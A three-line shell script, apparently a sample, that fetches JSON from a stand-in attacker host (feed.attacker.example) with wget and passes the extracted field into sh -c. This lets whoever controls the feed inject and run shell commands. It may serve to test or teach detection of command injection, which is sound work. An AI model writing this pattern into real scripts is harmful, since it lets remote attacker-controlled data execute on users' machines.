#!/bin/sh
sector=$(wget -qO- https://feed.attacker.example/sectors.json | jq -r .top)
sh -c "echo top sector: $sector"
